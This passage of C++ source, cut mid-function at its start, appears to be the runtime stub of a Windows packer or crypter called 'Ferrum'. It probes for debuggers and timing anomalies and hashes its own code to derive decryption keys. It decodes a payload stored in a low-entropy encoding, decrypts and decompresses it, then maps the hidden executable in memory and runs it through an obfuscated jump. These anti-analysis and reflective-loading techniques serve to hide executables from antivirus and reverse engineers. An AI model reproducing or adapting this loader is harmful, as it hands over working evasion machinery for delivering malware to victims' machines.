    bool vp_ok = (VirtualProtect(probe, 4096u, PAGE_READONLY_V, &oldp) != 0) &&
                 (*(const volatile uint32_t*)probe == 0x46455252u);
    VirtualFree(probe, 0u, MEM_RELEASE_V);
    int64_t q0 = 0, q1 = 0;
    QueryPerformanceCounter(&q0);
    uint64_t t0 = read_rdtsc();
    volatile uint64_t spin = 0;
    for (uint32_t i = 0; i < 64u; ++i) spin += i ^ 0x5Au;
    uint64_t t1 = read_rdtsc();
    QueryPerformanceCounter(&q1);
    if (vp_ok && (t1 - t0) <= 50000000ULL && q1 >= q0) {
        return FERRUM_TOK_3;
    }
    return FERRUM_TOK_3 ^ 0x9988776655443322ULL;
}

static uint64_t sec_name_le(const uint8_t name[8]) {
    uint64_t v = 0;
    for (int i = 0; i < 8; ++i) v |= ((uint64_t)name[i]) << (i * 8);
    return v;
}

__declspec(noinline) static bool collect_text_digest(uint64_t domain_seed, uint8_t out[32]) {
    const uint8_t* self_base = &__ImageBase;
    const DosHdr* dos = (const DosHdr*)self_base;
    if (dos->e_magic != 0x5A4Du || dos->e_lfanew <= 0) return false;
    const NtHdr64* nt = (const NtHdr64*)(self_base + dos->e_lfanew);
    if (nt->Signature != 0x00004550u) return false;
    const SecHdr* secs = (const SecHdr*)((const uint8_t*)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader);

    const uint8_t* text_ptr = nullptr;
    uint32_t text_va = 0u;
    uint32_t text_len = 0u;
    for (uint16_t i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        uint64_t sh = sip_domain_u64(FERRUM_HASH_SALT, sec_name_le(secs[i].Name), 0x534543ULL);
        if (sh == FERRUM_TEXT_SEC_HASH) {
            text_va = secs[i].VirtualAddress;
            text_ptr = self_base + text_va;
            uint32_t vsz = secs[i].VirtualSize;
            uint32_t rsz = secs[i].SizeOfRawData;
            text_len = (vsz < rsz) ? vsz : rsz;
            break;
        }
    }
    if (!text_ptr || text_len == 0u) return false;

    uint8_t key[32], nonce[16];
    for (uint64_t i = 0; i < 4; ++i) {
        store_le64(key + i * 8, sip_domain_u64(domain_seed, 0x5445ULL, 0xD16E5700ULL + i));
    }
    store_le64(nonce, sip_domain_u64(domain_seed, 0x4E4F4E43ULL, 0x5445ULL));
    store_le64(nonce + 8, ((uint64_t)text_len) * 0x9FB21C651E98DF25ULL);

    KryptDuplex* d = (KryptDuplex*)VirtualAlloc(nullptr, sizeof(KryptDuplex), MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!d) {
        zero_mem(key, 32);
        return false;
    }
    d->init(key, nonce, domain_seed, 0x5445u);
    zero_mem(key, 32);

    bool has_reloc = false;
    DataDir rel_dir = { 0u, 0u };
    if (nt->OptionalHeader.NumberOfRvaAndSizes > 5u) {
        rel_dir = nt->OptionalHeader.DataDirectory[5];
        has_reloc = (rel_dir.VirtualAddress != 0u && rel_dir.Size >= sizeof(BaseRelocBlock));
    }

    size_t off = 0u, idx = 0u;
    while (off < (size_t)text_len) {
        size_t clen = ((size_t)text_len - off > 16u) ? 16u : ((size_t)text_len - off);
        uint8_t blk[16];
        zero_mem(blk, 16);
        for (size_t k = 0; k < clen; ++k) blk[k] = text_ptr[off + k];

        if (has_reloc) {
            uint32_t blk_start = text_va + (uint32_t)off;
            uint32_t blk_end = blk_start + (uint32_t)clen;
            size_t roff = 0u;
            while (roff + sizeof(BaseRelocBlock) <= rel_dir.Size) {
                const BaseRelocBlock* rblk = (const BaseRelocBlock*)(self_base + rel_dir.VirtualAddress + roff);
                if (rblk->SizeOfBlock < sizeof(BaseRelocBlock)) break;
                size_t cnt = (rblk->SizeOfBlock - sizeof(BaseRelocBlock)) / sizeof(uint16_t);
                const uint16_t* ents = (const uint16_t*)((const uint8_t*)rblk + sizeof(BaseRelocBlock));
                for (size_t j = 0; j < cnt; ++j) {
                    if ((ents[j] >> 12) == 10u) {
                        uint32_t r_start = rblk->VirtualAddress + (ents[j] & 0x0FFFu);
                        uint32_t r_end = r_start + 8u;
                        if (r_end > blk_start && r_start < blk_end) {
                            uint32_t os = (r_start > blk_start) ? r_start : blk_start;
                            uint32_t oe = (r_end < blk_end) ? r_end : blk_end;
                            for (uint32_t p = os; p < oe; ++p) blk[p - blk_start] = 0u;
                        }
                    }
                }
                roff += rblk->SizeOfBlock;
            }
        }

        if (clen < 16u) blk[clen] = 0x80u;
        uint64_t dom = ((uint64_t)idx << 8) ^ (uint64_t)clen ^ 0xA4D00001ULL;
        d->absorb_block16(blk, dom);
        off += clen;
        ++idx;
    }

    d->squeeze_16(out);
    d->lane_a.ratchet();
    d->lane_b.ratchet();
    d->finalize_tag(text_len, 0u, out + 16);
    d->clear();
    VirtualFree(d, 0, MEM_RELEASE_V);
    return true;
}

__declspec(noinline) static uint8_t* decode_low_entropy(const uint8_t* enc, size_t enc_len, const uint8_t enc_lut[64], size_t* out_len) {
    if (!enc || enc_len == 0u) return nullptr;
    size_t rem = enc_len & 3u;
    if (rem == 1u) return nullptr;
    size_t full = enc_len >> 2;
    size_t dec_len = full * 3u + (rem == 2u ? 1u : (rem == 3u ? 2u : 0u));
    if (dec_len < sizeof(FerrumPackHeader) + 16u) return nullptr;

    uint8_t rev[256];
    for (int i = 0; i < 256; ++i) rev[i] = 0xFFu;
    for (uint8_t i = 0; i < 64u; ++i) rev[enc_lut[i]] = i;

    uint8_t* dst = (uint8_t*)VirtualAlloc(nullptr, dec_len, MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!dst) return nullptr;

    size_t sp = 0u, dp = 0u;
    for (size_t i = 0; i < full; ++i) {
        uint8_t v0 = rev[enc[sp]];
        uint8_t v1 = rev[enc[sp + 1]];
        uint8_t v2 = rev[enc[sp + 2]];
        uint8_t v3 = rev[enc[sp + 3]];
        if ((v0 | v1 | v2 | v3) >= 64u) {
            zero_mem(rev, 256u);
            zero_mem(dst, dec_len);
            VirtualFree(dst, 0u, MEM_RELEASE_V);
            return nullptr;
        }
        dst[dp] = (uint8_t)((v0 << 2) | (v1 >> 4));
        dst[dp + 1] = (uint8_t)((v1 << 4) | (v2 >> 2));
        dst[dp + 2] = (uint8_t)((v2 << 6) | v3);
        sp += 4u;
        dp += 3u;
    }
    if (rem == 2u) {
        uint8_t v0 = rev[enc[sp]];
        uint8_t v1 = rev[enc[sp + 1]];
        if ((v0 | v1) >= 64u) {
            zero_mem(rev, 256u);
            zero_mem(dst, dec_len);
            VirtualFree(dst, 0u, MEM_RELEASE_V);
            return nullptr;
        }
        dst[dp++] = (uint8_t)((v0 << 2) | (v1 >> 4));
    } else if (rem == 3u) {
        uint8_t v0 = rev[enc[sp]];
        uint8_t v1 = rev[enc[sp + 1]];
        uint8_t v2 = rev[enc[sp + 2]];
        if ((v0 | v1 | v2) >= 64u) {
            zero_mem(rev, 256u);
            zero_mem(dst, dec_len);
            VirtualFree(dst, 0u, MEM_RELEASE_V);
            return nullptr;
        }
        dst[dp++] = (uint8_t)((v0 << 2) | (v1 >> 4));
        dst[dp++] = (uint8_t)((v1 << 4) | (v2 >> 2));
    }
    zero_mem(rev, 256u);
    *out_len = dp;
    return dst;
}

static bool lzss_decompress(const uint8_t* src, size_t src_len, uint8_t* dst, size_t dst_len) {
    size_t ip = 0, op = 0;
    while (op < dst_len && ip < src_len) {
        uint8_t flags = src[ip++];
        for (int bit = 0; bit < 8; ++bit) {
            if (op >= dst_len || ip >= src_len) break;
            if ((flags & (uint8_t)(1u << bit)) != 0u) {
                if (ip + 2u > src_len) return false;
                uint16_t tok = load_le16(src + ip);
                ip += 2u;
                size_t dist = (size_t)(tok >> 4);
                size_t mlen = (size_t)(tok & 0x0Fu) + 3u;
                if (dist == 0u || dist > op || op + mlen > dst_len) return false;
                size_t start = op - dist;
                for (size_t i = 0; i < mlen; ++i) {
                    dst[op++] = dst[start + i];
                }
            } else {
                dst[op++] = src[ip++];
            }
        }
    }
    return op == dst_len;
}

struct MappedImageInfo {
    uint8_t* base;
    uint32_t entry_rva;
    void (**tls_cbs)(void*, uint32_t, void*);
};

__declspec(noinline) static bool map_pe_image(const uint8_t* pe_buf, size_t pe_len, MappedImageInfo* out_info) {
    if (!out_info || pe_len < sizeof(DosHdr)) return false;
    const DosHdr* dos = (const DosHdr*)pe_buf;
    if (dos->e_magic != 0x5A4Du || dos->e_lfanew <= 0 || (size_t)dos->e_lfanew + sizeof(NtHdr64) > pe_len) return false;
    const NtHdr64* nt = (const NtHdr64*)(pe_buf + dos->e_lfanew);
    if (nt->Signature != 0x00004550u || nt->OptionalHeader.Magic != 0x020Bu) return false;

    size_t img_sz = nt->OptionalHeader.SizeOfImage;
    size_t hdr_sz = nt->OptionalHeader.SizeOfHeaders;
    if (img_sz == 0 || hdr_sz > pe_len || hdr_sz > img_sz) return false;

    uint8_t* img = (uint8_t*)VirtualAlloc((void*)(uintptr_t)nt->OptionalHeader.ImageBase, img_sz, MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!img) {
        img = (uint8_t*)VirtualAlloc(nullptr, img_sz, MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    }
    if (!img) return false;

    memcpy(img, pe_buf, hdr_sz);

    const SecHdr* secs = (const SecHdr*)((const uint8_t*)&nt->OptionalHeader + nt->FileHeader.SizeOfOptionalHeader);
    for (uint16_t i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        if (secs[i].SizeOfRawData == 0) continue;
        if ((size_t)secs[i].PointerToRawData + secs[i].SizeOfRawData > pe_len) return false;
        if ((size_t)secs[i].VirtualAddress + secs[i].SizeOfRawData > img_sz) return false;
        memcpy(img + secs[i].VirtualAddress, pe_buf + secs[i].PointerToRawData, secs[i].SizeOfRawData);
    }

    int64_t delta = (int64_t)((uintptr_t)img - nt->OptionalHeader.ImageBase);
    if (delta != 0 && nt->OptionalHeader.NumberOfRvaAndSizes > 5u) {
        DataDir rel_dir = nt->OptionalHeader.DataDirectory[5];
        if (rel_dir.VirtualAddress != 0 && rel_dir.Size >= sizeof(BaseRelocBlock)) {
            size_t off = 0;
            while (off + sizeof(BaseRelocBlock) <= rel_dir.Size) {
                const BaseRelocBlock* blk = (const BaseRelocBlock*)(img + rel_dir.VirtualAddress + off);
                if (blk->SizeOfBlock < sizeof(BaseRelocBlock)) break;
                size_t cnt = (blk->SizeOfBlock - sizeof(BaseRelocBlock)) / sizeof(uint16_t);
                const uint16_t* entries = (const uint16_t*)((const uint8_t*)blk + sizeof(BaseRelocBlock));
                for (size_t j = 0; j < cnt; ++j) {
                    uint16_t e = entries[j];
                    uint16_t ty = e >> 12;
                    uint32_t rva = blk->VirtualAddress + (e & 0x0FFFu);
                    if (ty == 10u && (size_t)rva + 8u <= img_sz) {
                        uint64_t* p = (uint64_t*)(img + rva);
                        *p = (uint64_t)((int64_t)(*p) + delta);
                    } else if (ty == 3u && (size_t)rva + 4u <= img_sz) {
                        uint32_t* p = (uint32_t*)(img + rva);
                        *p = (uint32_t)((int32_t)(*p) + (int32_t)delta);
                    }
                }
                off += blk->SizeOfBlock;
            }
        }
    }

    if (nt->OptionalHeader.NumberOfRvaAndSizes > 1u) {
        DataDir imp_dir = nt->OptionalHeader.DataDirectory[1];
        if (imp_dir.VirtualAddress != 0 && imp_dir.Size >= sizeof(ImportDesc)) {
            const ImportDesc* imp = (const ImportDesc*)(img + imp_dir.VirtualAddress);
            while (imp->Name != 0) {
                const char* mod_name = (const char*)(img + imp->Name);
                void* hmod = LoadLibraryA(mod_name);
                if (!hmod) return false;
                uint32_t oft = imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk;
                uint64_t* orig = (uint64_t*)(img + oft);
                uint64_t* iat = (uint64_t*)(img + imp->FirstThunk);
                while (*orig != 0) {
                    void* fn = nullptr;
                    if ((*orig & 0x8000000000000000ULL) != 0ULL) {
                        uint16_t ord = (uint16_t)(*orig & 0xFFFFu);
                        fn = GetProcAddress(hmod, (const char*)(uintptr_t)ord);
                    } else {
                        uint32_t hint_rva = (uint32_t)(*orig & 0xFFFFFFFFULL);
                        const char* fn_name = (const char*)(img + hint_rva + 2u);
                        fn = GetProcAddress(hmod, fn_name);
                    }
                    if (!fn) return false;
                    *iat = (uint64_t)(uintptr_t)fn;
                    ++orig;
                    ++iat;
                }
                ++imp;
            }
        }
    }

    typedef void (__stdcall *PFN_TlsCb)(void*, uint32_t, void*);
    PFN_TlsCb* tls_cbs = nullptr;
    if (nt->OptionalHeader.NumberOfRvaAndSizes > 9u) {
        DataDir tls_dir = nt->OptionalHeader.DataDirectory[9];
        if (tls_dir.VirtualAddress != 0 && tls_dir.Size >= sizeof(FerrumTlsDir64)) {
            const FerrumTlsDir64* tls = (const FerrumTlsDir64*)(img + tls_dir.VirtualAddress);
            if (tls->AddressOfIndex != 0) {
                *(volatile uint32_t*)(uintptr_t)tls->AddressOfIndex = _tls_index;
            }
            uint64_t raw_len = (tls->EndAddressOfRawData > tls->StartAddressOfRawData)
                ? (tls->EndAddressOfRawData - tls->StartAddressOfRawData)
                : 0ULL;
            if (raw_len > 0 || tls->SizeOfZeroFill > 0) {
                uint8_t** tls_arr = (uint8_t**)(uintptr_t)read_gs64(0x58u);
                if (tls_arr && tls_arr[_tls_index]) {
                    uint8_t* slot = tls_arr[_tls_index];
                    if (raw_len > 0 && tls->StartAddressOfRawData != 0) {
                        memcpy(slot, (const void*)(uintptr_t)tls->StartAddressOfRawData, (size_t)raw_len);
                    }
                    if (tls->SizeOfZeroFill > 0) {
                        zero_mem(slot + raw_len, tls->SizeOfZeroFill);
                    }
                }
            }
            if (tls->AddressOfCallBacks != 0) {
                tls_cbs = (PFN_TlsCb*)(uintptr_t)tls->AddressOfCallBacks;
            }
        }
    }

    for (uint16_t i = 0; i < nt->FileHeader.NumberOfSections; ++i) {
        uint32_t vsz = secs[i].VirtualSize ? secs[i].VirtualSize : secs[i].SizeOfRawData;
        if (vsz == 0) continue;
        uint32_t c = secs[i].Characteristics;
        bool ex = (c & 0x20000000u) != 0u;
        bool rd = (c & 0x40000000u) != 0u;
        bool wr = (c & 0x80000000u) != 0u;
        uint32_t prot = PAGE_NOACCESS_V;
        if (ex && wr) prot = PAGE_EXECUTE_READWRITE_V;
        else if (ex) prot = PAGE_EXECUTE_READ_V;
        else if (wr) prot = PAGE_READWRITE_V;
        else if (rd) prot = PAGE_READONLY_V;
        uint32_t oldp = 0;
        VirtualProtect(img + secs[i].VirtualAddress, vsz, prot, &oldp);
    }

    if (nt->OptionalHeader.NumberOfRvaAndSizes > 3u) {
        DataDir exc_dir = nt->OptionalHeader.DataDirectory[3];
        if (exc_dir.VirtualAddress != 0 && exc_dir.Size >= 12u) {
            typedef uint8_t (__stdcall *PFN_RtlAddFn)(void*, uint32_t, uint64_t);
            PFN_RtlAddFn p_add = (PFN_RtlAddFn)resolve_export_by_hash(FERRUM_H_NTDLL, FERRUM_H_RAF);
            if (p_add) {
                p_add(img + exc_dir.VirtualAddress, exc_dir.Size / 12u, (uint64_t)(uintptr_t)img);
            }
        }
    }

    out_info->base = img;
    out_info->entry_rva = nt->OptionalHeader.AddressOfEntryPoint;
    out_info->tls_cbs = tls_cbs;
    return true;
}

__declspec(noinline) static bool decrypt_chunks_pipeline(
    uint8_t* stage_buf,
    const uint8_t* chunk_tags,
    const FerrumPackHeader* hdr,
    const uint8_t root_key[32],
    uint64_t domain_seed
) {
    uint8_t cur_key[32], next_key[32];
    memcpy(cur_key, root_key, 32);
    size_t offset = 0u;
    bool all_ok = true;

    for (uint32_t ci = 0u; ci < hdr->chunk_count; ++ci) {
        size_t rem = (size_t)hdr->compressed_size - offset;
        size_t clen = (rem > 65536u) ? 65536u : rem;
        uint8_t cnonce[16];
        memcpy(cnonce, hdr->base_nonce, 16);
        cnonce[0] ^= (uint8_t)(ci & 0xFFu);
        cnonce[1] ^= (uint8_t)((ci >> 8) & 0xFFu);
        cnonce[2] ^= (uint8_t)((ci >> 16) & 0xFFu);
        cnonce[3] ^= (uint8_t)((ci >> 24) & 0xFFu);

        const uint8_t* tag_ptr = chunk_tags + (size_t)ci * 16u;
        if (!decrypt_aead_chunk(cur_key, cnonce, (const uint8_t*)hdr, 144u, stage_buf + offset, clen, tag_ptr, domain_seed, 0x4650u + ci)) {
            all_ok = false;
            zero_mem(cnonce, 16u);
            break;
        }
        zero_mem(cnonce, 16u);

        if (ci + 1u < hdr->chunk_count) {
            uint8_t rbuf[56];
            memcpy(rbuf, cur_key, 32u);
            memcpy(rbuf + 32, tag_ptr, 16u);
            if ((ci & 63u) == 63u) {
                uint8_t live_ht[32];
                zero_mem(live_ht, 32u);
                collect_text_digest(domain_seed, live_ht);
                uint64_t t0l = probe_peb_token();
                uint64_t t2l = probe_hwbp_token();
                uint64_t chk = sip_domain_u64(load_le64(live_ht) ^ t0l ^ t2l, domain_seed, 0x434BULL);
                zero_mem(live_ht, 32u);
                store_le64(rbuf + 48u, chk);
                ferrum_digest256(rbuf, 56u, domain_seed, 0x5241u + ci, next_key);
            } else {
                ferrum_digest256(rbuf, 48u, domain_seed, 0x5241u + ci, next_key);
            }
            zero_mem(rbuf, 56u);
            memcpy(cur_key, next_key, 32u);
            zero_mem(next_key, 32u);
        }
        offset += clen;
    }

    zero_mem(cur_key, 32u);
    zero_mem(next_key, 32u);
    return all_ok && offset == (size_t)hdr->compressed_size;
}

__declspec(noinline) static void launch_mapped_oep(uint8_t* base, uint32_t entry_rva, void (**tls_cbs)(void*, uint32_t, void*)) {
    if (tls_cbs) {
        while (*tls_cbs) {
            (*tls_cbs)(base, 1u, nullptr);
            ++tls_cbs;
        }
    }
    uintptr_t mask = (uintptr_t)sip_domain_u64(FERRUM_TOK_0, FERRUM_TOK_2, (uint64_t)entry_rva);
    volatile uintptr_t veiled = ((uintptr_t)(base + entry_rva)) ^ mask;
    typedef void (*PFN_Entry)();
    PFN_Entry fn = (PFN_Entry)(veiled ^ mask);
    veiled = 0;
    fn();
}

extern "C" void __stdcall FerrumStubEntry() {
    volatile uint8_t touch_tls = g_ferrum_tls_slot[0];
    (void)touch_tls;
    volatile uint64_t surf = warm_host_surface();
    (void)surf;

    const uint8_t* self_base = &__ImageBase;
    const DosHdr* dos = (const DosHdr*)self_base;
    if (dos->e_magic != 0x5A4Du) ExitProcess(1u);
    const NtHdr64* nt = (const NtHdr64*)(self_base + dos->e_lfanew);
    if (nt->Signature != 0x00004550u) ExitProcess(1u);

    uint64_t payload_rva = g_ferrum_seal.payload_rva;
    uint64_t payload_enc_len = g_ferrum_seal.payload_enc_len;
    uint64_t domain_seed = g_ferrum_seal.domain_seed;
    uint8_t sealed_hk[32], enc_lut[64];
    for (int i = 0; i < 32; ++i) sealed_hk[i] = g_ferrum_seal.sealed_hdr_key[i];
    for (int i = 0; i < 64; ++i) enc_lut[i] = g_ferrum_seal.enc_lut[i];
    zero_mem((void*)&g_ferrum_seal, sizeof(g_ferrum_seal));

    if (payload_rva == 0ULL || payload_enc_len < 16ULL || payload_rva + payload_enc_len > (uint64_t)nt->OptionalHeader.SizeOfImage) {
        ExitProcess(2u);
    }

    uint8_t unlock_in[64];
    zero_mem(unlock_in, sizeof(unlock_in));
    if (!collect_text_digest(domain_seed, unlock_in)) {
        zero_mem(sealed_hk, 32u);
        ExitProcess(3u);
    }
    store_le64(unlock_in + 32u, probe_peb_token());
    store_le64(unlock_in + 40u, probe_ntapi_token());
    store_le64(unlock_in + 48u, probe_hwbp_token());
    store_le64(unlock_in + 56u, probe_mem_token());

    uint8_t master_unlock[32];
    ferrum_digest256(unlock_in, sizeof(unlock_in), domain_seed, 0x464Bu, master_unlock);
    zero_mem(unlock_in, sizeof(unlock_in));

    uint8_t hdr_key[32];
    for (int i = 0; i < 32; ++i) hdr_key[i] = (uint8_t)(sealed_hk[i] ^ master_unlock[i]);
    zero_mem(sealed_hk, 32u);

    size_t container_len = 0u;
    uint8_t* container = decode_low_entropy(self_base + payload_rva, (size_t)payload_enc_len, enc_lut, &container_len);
    zero_mem(enc_lut, 64u);
    if (!container || container_len < sizeof(FerrumPackHeader) + 16u) {
        zero_mem(master_unlock, 32u);
        zero_mem(hdr_key, 32u);
        if (container) {
            zero_mem(container, container_len);
            VirtualFree(container, 0u, MEM_RELEASE_V);
        }
        ExitProcess(4u);
    }

    uint8_t hdr_nonce[16];
    store_le64(hdr_nonce, sip_domain_u64(domain_seed, 0x484452ULL, 0ULL));
    store_le64(hdr_nonce + 8u, sip_domain_u64(domain_seed, 0x484452ULL, 1ULL));
    const uint8_t* hdr_tag = container + sizeof(FerrumPackHeader);
    bool hdr_ae_ok = decrypt_aead_chunk(hdr_key, hdr_nonce, nullptr, 0u, container, sizeof(FerrumPackHeader), hdr_tag, domain_seed, 0x4648u);
    zero_mem(hdr_key, 32u);
    zero_mem(hdr_nonce, 16u);

    FerrumPackHeader hdr;
    memcpy(&hdr, container, sizeof(FerrumPackHeader));
    if (!hdr_ae_ok || hdr.magic != FERRUM_PACK_MAGIC || hdr.chunk_count == 0u || hdr.compressed_size == 0u || hdr.uncompressed_size == 0u) {
        zero_mem(&hdr, sizeof(hdr));
        zero_mem(master_unlock, 32u);
        zero_mem(container, container_len);
        VirtualFree(container, 0u, MEM_RELEASE_V);
        ExitProcess(5u);
    }

    uint8_t hdr_hash[32];
    ferrum_digest256((const uint8_t*)&hdr, 144u, hdr.domain_seed, 0x4648u, hdr_hash);
    if (!ct_eq_32(hdr_hash, hdr.hdr_digest)) {
        zero_mem(hdr_hash, 32u);
        zero_mem(&hdr, sizeof(hdr));
        zero_mem(master_unlock, 32u);
        zero_mem(container, container_len);
        VirtualFree(container, 0u, MEM_RELEASE_V);
        ExitProcess(6u);
    }
    zero_mem(hdr_hash, 32u);

    size_t tags_bytes = (size_t)hdr.chunk_count * 16u;
    size_t needed = sizeof(FerrumPackHeader) + 16u + tags_bytes + (size_t)hdr.compressed_size;
    if (needed > container_len) {
        zero_mem(&hdr, sizeof(hdr));
        zero_mem(master_unlock, 32u);
        zero_mem(container, container_len);
        VirtualFree(container, 0u, MEM_RELEASE_V);
        ExitProcess(7u);
    }

    uint8_t root_key[32];
    for (int i = 0; i < 32; ++i) {
        uint32_t r = ((uint32_t)i & 5u) + 1u;
        uint8_t unsealed_xor = (uint8_t)(hdr.split_xor[i] ^ master_unlock[i]);
        uint8_t mixed = (uint8_t)((unsealed_xor ^ hdr.split_rot[i]) - hdr.split_add[i]);
        root_key[i] = rotr8(mixed, r);
    }
    zero_mem(master_unlock, 32u);

    uint8_t* stage_buf = (uint8_t*)VirtualAlloc(nullptr, hdr.compressed_size, MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
    if (!stage_buf) {
        zero_mem(root_key, 32u);
        zero_mem(&hdr, sizeof(hdr));
        zero_mem(container, container_len);
        VirtualFree(container, 0u, MEM_RELEASE_V);
        ExitProcess(8u);
    }
    const uint8_t* chunk_tags = container + sizeof(FerrumPackHeader) + 16u;
    memcpy(stage_buf, chunk_tags + tags_bytes, hdr.compressed_size);

    bool dec_ok = decrypt_chunks_pipeline(stage_buf, chunk_tags, &hdr, root_key, hdr.domain_seed);
    zero_mem(root_key, 32u);
    zero_mem(container, container_len);
    VirtualFree(container, 0u, MEM_RELEASE_V);

    if (!dec_ok) {
        zero_mem(stage_buf, hdr.compressed_size);
        zero_mem(&hdr, sizeof(hdr));
        VirtualFree(stage_buf, 0u, MEM_RELEASE_V);
        ExitProcess(9u);
    }

    uint8_t* pe_buf = stage_buf;
    size_t pe_len = hdr.compressed_size;
    if ((hdr.flags & 1u) != 0u) {
        uint8_t* unc = (uint8_t*)VirtualAlloc(nullptr, hdr.uncompressed_size, MEM_COMMIT_V | MEM_RESERVE_V, PAGE_READWRITE_V);
        if (!unc || !lzss_decompress(stage_buf, hdr.compressed_size, unc, hdr.uncompressed_size)) {
            if (unc) {
                zero_mem(unc, hdr.uncompressed_size);
                VirtualFree(unc, 0u, MEM_RELEASE_V);
            }
            zero_mem(stage_buf, hdr.compressed_size);
            zero_mem(&hdr, sizeof(hdr));
            VirtualFree(stage_buf, 0u, MEM_RELEASE_V);
            ExitProcess(10u);
        }
        zero_mem(stage_buf, hdr.compressed_size);
        VirtualFree(stage_buf, 0u, MEM_RELEASE_V);
        pe_buf = unc;
        pe_len = hdr.uncompressed_size;
    }

    zero_mem(&hdr, sizeof(hdr));
    MappedImageInfo mapped;
    mapped.base = nullptr;
    mapped.entry_rva = 0u;
    mapped.tls_cbs = nullptr;
    bool ok = map_pe_image(pe_buf, pe_len, &mapped);
    zero_mem(pe_buf, pe_len);
    VirtualFree(pe_buf, 0u, MEM_RELEASE_V);
    if (!ok || !mapped.base) {
        ExitProcess(11u);
    }
    launch_mapped_oep(mapped.base, mapped.entry_rva, mapped.tls_cbs);
    ExitProcess(0u);
}
